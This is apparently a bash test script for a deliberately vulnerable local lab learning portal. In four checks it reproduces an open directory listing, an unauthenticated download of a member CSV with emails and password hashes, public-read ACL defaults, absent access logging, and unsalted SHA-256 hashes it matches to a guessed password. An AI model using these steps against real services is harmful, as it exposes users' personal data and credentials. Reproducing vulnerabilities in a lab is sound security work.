#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で、保管領域のアクセス制限の不備を4つの観点で再現する。
# 1件でも期待と違えば終了コード 1 で止まる。対象は 127.0.0.1 の自分のラボだけ。
set -euo pipefail

# Compose ファイルのある場所で docker compose を実行する。スクリプトを別の場所へ置いて実行した場合は、
# 現在のディレクトリ（ラボの作業ディレクトリ）をそのまま使う。
SCRIPT_ROOT="$(cd "$(dirname "$0")/.." && pwd)"
if [[ -f "${SCRIPT_ROOT}/docker-compose.yml" ]]; then
  cd "$SCRIPT_ROOT"
fi
PORT="${LAB_PORT:-21140}"
BASE_URL="http://127.0.0.1:${PORT}"
EXPORT_KEY="exports/member_export_20260401.csv"

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: $cmd" >&2
    exit 1
  fi
done

if ! docker compose config --quiet >/dev/null 2>&1; then
  echo "ERROR: no Compose project found in $(pwd); run this script from the lab repository root" >&2
  exit 1
fi

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# get_ok <step> <out> <path> [token]：200 以外なら「再現できなかった」として終了コード 1 で止める
get_ok() {
  local step="$1" out="$2" path="$3" tok="${4:-}" code
  local args=(-sS -m 5 -o "$out" -w '%{http_code}')
  if [[ -n "$tok" ]]; then
    args+=(-H "Authorization: Bearer ${tok}")
  fi
  if ! code="$(curl "${args[@]}" "${BASE_URL}${path}")"; then
    echo "ERROR: curl could not reach ${BASE_URL}${path}" >&2
    exit 1
  fi
  if [[ "$code" != "200" ]]; then
    echo "NOT REPRODUCED [${step}]: GET ${path} returned HTTP ${code} (expected 200 on the vulnerable main)" >&2
    exit 1
  fi
}

psql_q() {
  docker compose exec -T db psql -U postgres -d learning_portal -t -A -v ON_ERROR_STOP=1 -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-learning-portal-lab" and d.get("objects_ready")==2 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-learning-portal-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(psql_q "SELECT count(*) FROM storage_access_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read storage_access_logs count (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Layer 1 (config): web server publishes the whole storage area with directory listing ==="
get_ok 1 "$TMP_DIR/root_index.html" "/files/"
get_ok 1 "$TMP_DIR/exports_index.html" "/files/exports/"
get_ok 1 "$TMP_DIR/leaked.csv" "/files/${EXPORT_KEY}"

python3 - "$TMP_DIR/root_index.html" "$TMP_DIR/exports_index.html" "$TMP_DIR/leaked.csv" <<'PY'
import csv, io, pathlib, sys

root_idx = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
exp_idx = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
body = pathlib.Path(sys.argv[3]).read_text(encoding="utf-8")

if 'href="exports/"' not in root_idx or 'href="public/"' not in root_idx:
    sys.exit("FAIL: /files/ did not list exports/ and public/")
if "member_export_20260401.csv" not in exp_idx:
    sys.exit("FAIL: /files/exports/ did not list the export CSV")
rows = list(csv.DictReader(io.StringIO(body)))
if len(rows) != 6:
    sys.exit(f"FAIL: expected 6 rows in leaked CSV, got {len(rows)}")
need = {"display_name", "email", "password_hash"}
if not need <= set(rows[0].keys()):
    sys.exit(f"FAIL: leaked CSV header {list(rows[0].keys())} lacks {need}")
if rows[1]["display_name"] != "山田 太郎" or rows[1]["email"] != "taro.yamada@example.invalid":
    sys.exit("FAIL: unexpected leaked CSV content")
print(f"REPRODUCED [1]: /files/ lists the storage area; unauthenticated download of exports CSV returned {len(rows)} users (name, email, password_hash).")
PY

echo "=== [2] Layer 2 (permission): ACL defaults to public-read and the API checks no role ==="
get_ok 2 "$TMP_DIR/list_unauth.json" "/api/storage/objects"
get_ok 2 "$TMP_DIR/api_unauth.csv" "/api/storage/objects/${EXPORT_KEY}"
get_ok 2 "$TMP_DIR/api_learner.csv" "/api/storage/objects/${EXPORT_KEY}" tok_lab_learner
acl_default="$(psql_q "SELECT column_default FROM information_schema.columns WHERE table_name='storage_objects' AND column_name='acl';")"

python3 - "$TMP_DIR/list_unauth.json" "$TMP_DIR/api_unauth.csv" "$TMP_DIR/api_learner.csv" "$TMP_DIR/leaked.csv" "$acl_default" <<'PY'
import json, pathlib, sys

listing = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
unauth = pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")
learner = pathlib.Path(sys.argv[3]).read_text(encoding="utf-8")
leaked = pathlib.Path(sys.argv[4]).read_text(encoding="utf-8")
acl_default = sys.argv[5]

acl = {o["object_key"]: o["acl"] for o in listing.get("objects", [])}
if acl.get("exports/member_export_20260401.csv") != "public-read":
    sys.exit(f"FAIL: expected export ACL public-read in unauthenticated listing, got {acl}")
if "public-read" not in acl_default:
    sys.exit(f"FAIL: expected acl column default public-read, got {acl_default!r}")
if unauth != leaked or learner != leaked:
    sys.exit("FAIL: expected unauthenticated and learner API downloads to return the same CSV")
print("REPRODUCED [2]: ACL column default is public-read; the export inherited it, so the API served it to anonymous and non-admin users.")
PY

echo "=== [3] Layer 3 (operations): no access record is left for these downloads ==="
post_logs="$(psql_q "SELECT count(*) FROM storage_access_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new storage_access_logs rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [3]: 3 downloads of the export CSV left 0 rows in storage_access_logs (pre=${pre_logs}, post=${post_logs})."

echo "=== [4] Layer 4 (data): leaked hashes are unsalted SHA-256 and identical for the same password ==="
python3 - "$TMP_DIR/leaked.csv" <<'PY'
import csv, hashlib, io, pathlib, sys

rows = {r["email"]: r for r in csv.DictReader(io.StringIO(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")))}
guess = hashlib.sha256(b"Lab-Demo-Pass-01").hexdigest()
h1 = rows["taro.yamada@example.invalid"]["password_hash"]
h2 = rows["hanako.sato@example.invalid"]["password_hash"]
if not (h1 == guess and h2 == guess):
    sys.exit("FAIL: expected leaked hashes to equal unsalted sha256 of the demo password")
print("REPRODUCED [4]: two users' leaked hashes are identical and equal sha256('Lab-Demo-Pass-01') (a dictionary guess recovers them at once).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
